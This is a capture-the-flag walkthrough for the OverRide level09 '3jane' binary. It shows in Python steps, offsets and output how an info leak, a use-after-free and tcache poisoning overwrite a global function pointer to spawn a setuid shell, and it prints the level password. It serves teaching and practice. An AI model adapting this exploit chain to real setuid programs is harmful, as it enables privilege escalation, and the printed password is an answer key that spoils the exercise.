# OverRide - level09 (3jane) Walkthrough

> 64-bit **info-leak + UAF tcache poisoning**. This is the first level that does **not** print
> `win()` for you — you leak a code pointer via a read primitive, then poison tcache to allocate
> on top of a global function pointer and set it to `win`.
> **Result (level10 password): `e4sdx7tismu7maaler8h21wxa4vog0fe`**

level09 combines the techniques of level03 (safe-linking tcache poisoning) and level08 (UAF), and
adds the piece every "real" exploit needs: **leaking the base yourself**.

---

## 0. Goal

`3jane` is setuid `flag09`; `main()` runs `setreuid(geteuid(), geteuid())`:

```
$ cat /home/flag09/.pass
e4sdx7tismu7maaler8h21wxa4vog0fe
```

The only hijackable call is `obj_commit()`:

```c
static void (*g_final)(void) __attribute__((aligned(16)));   // global @ 0x4040
static void obj_commit(void) { g_final(); }                   // our trigger
```

So we must set **`g_final = win`**. But `main()` prints **no** address — we have to find `win`.

---

## 1. Recon

### 1-1. The object & commands (`3jane.c`)

```c
typedef struct obj_s {
    void (*finalize)(struct obj_s *);   // +0   (a code pointer, readable)
    unsigned long id;                    // +8
    char data[32];                       // +16  -> sizeof 48 -> 0x40 chunk
} obj_t;
static obj_t *heap[16];

obj_new(i)   : heap[i] = malloc(48); heap[i]->finalize = default_finalize; ...
obj_release(i): free(heap[i]);                 // ★ no NULL -> UAF
obj_edit(i)  : n = rd_long(); if (n>48) n=48;  // clamped: no overflow
               read(fd, heap[i], n);            // writes from offset 0
obj_view(i)  : write(fd, heap[i], 48);          // ★ dumps the whole object
obj_commit() : g_final();
```

### 1-2. The three bugs that chain

1. **`obj_view` is an info leak.** It prints 48 bytes starting at offset 0, i.e. the `finalize`
   function pointer — a code address that defeats PIE.
2. **`obj_release` is a UAF.** The slot keeps pointing at the freed chunk, so `view`/`edit` keep
   working on free memory. On a freed chunk, offset 0 is the tcache `fd`, so:
   - `view` a freed chunk → leak the (safe-linked) `fd`.
   - `edit` a freed chunk → overwrite the `fd` (tcache poison).
3. **`obj_edit` writes from offset 0** (clamped to 48 — no overflow), which is exactly where the
   `fd` lives.

### 1-3. Offsets (from disassembly; the functions are inlined into `main`)

```
0x12e9  default_finalize   (stored into heap[i]->finalize -> what obj_view leaks)
0x13ce  win                (contains system("/bin/sh"))
0x4040  g_final            (16-aligned; the global obj_commit calls)
0x4048  obj_seq   0x4060  heap[16]
```

`base = leaked_finalize - 0x12e9`, then `win = base + 0x13ce`, `&g_final = base + 0x4040`.

---

## 2. Leaking, step by step

### 2-1. Code base (safe-linking is irrelevant here)

```python
new(0)
finalize = u64(view(0)[:8])        # == base + 0x12e9
base = finalize - 0x12e9
```

### 2-2. Heap page (needed for safe-linking)

A tcache `fd` is stored as `(chunk >> 12) ^ next`. The **first** chunk freed into an empty bin has
`next == NULL`, so its `fd == chunk >> 12`:

```python
release(0)                         # bin: [A], A.fd = A>>12
heap_page = u64(view(0)[:8])       # == A >> 12   (exactly what PROTECT_PTR needs)
```

---

## 3. Poison tcache to allocate on `&g_final`

```python
release(1)                             # tcache: B -> A   (count = 2)
edit(1, p64(heap_page ^ g_final))      # B.fd = PROTECT_PTR(B, &g_final)  (B>>12 == heap_page)
new(2)                                 # malloc -> B
new(3)                                 # malloc -> &g_final   (16-aligned -> passes check)
edit(3, p64(win))                      # g_final = win
commit()                               # g_final() == win() -> system("/bin/sh")
```

### Why slot 3 for the poisoned allocation

`obj_new` doesn't just hand back the chunk — it also runs
`heap[i]->finalize = default_finalize; heap[i]->id = seq; memset(heap[i]->data, 0, 32)`. With the
chunk placed at `&g_final (0x4040)`, that `memset` zeroes `0x4050..0x4070`, which overlaps
`heap[0]`/`heap[1]` (array at `0x4060`). Choosing **slot 3** keeps `heap[3]` at `0x4078`, *outside*
the zeroed range, so the slot survives and `edit(3, p64(win))` can still fix `g_final`.
(`obj_new`'s own `finalize=default_finalize` write to `0x4040` is overwritten by that `edit`.)

Count ≥ 2 before the two `new`s (two frees) is required, exactly as in level03, so the second
allocation is still served from the poisoned bin.

---

## 4. Result

```
$ python3 exploit.py
[+] default_finalize = 0x63b2bcaea2e9
[+] elf base         = 0x63b2bcae9000
[+] win()            = 0x63b2bcaea3ce
[+] &g_final         = 0x63b2bcaed040
[+] heap page        = 0x63b2ddc52
uid=1021(flag09) gid=1012(level09) groups=1012(level09),1001(levelgroup)
FLAG09:
e4sdx7tismu7maaler8h21wxa4vog0fe
```

**level10 password: `e4sdx7tismu7maaler8h21wxa4vog0fe`**  (verified: logs in as `level10`).

---

## 5. One-line summary (for review)

```
no printed win -> leak it: obj_view dumps finalize (code ptr) -> elf base -> win, &g_final
  └─ release+view a lone chunk -> heap page (A>>12)            (safe-linking fd)
      └─ release a 2nd chunk (count 2) -> edit freed fd = page ^ &g_final
          └─ new, new -> 2nd alloc == &g_final  (slot 3 dodges obj_new's memset)
              └─ edit -> g_final = win
                  └─ commit -> g_final() == win() -> system("/bin/sh")
                      └─ setreuid in main() => shell is flag09 => read /home/flag09/.pass
```

**Takeaways**
- When the program doesn't hand you a code address, a **read primitive over an object that holds a
  function pointer** is your PIE defeat.
- One freed chunk serves two purposes at offset 0: `view` leaks its safe-linked `fd` (heap base),
  `edit` rewrites it (poison).
- Mind the allocator's *side effects*: `obj_new` zeroes `data`, so pick the target slot/offset so
  the bookkeeping writes don't destroy the very pointer you need.
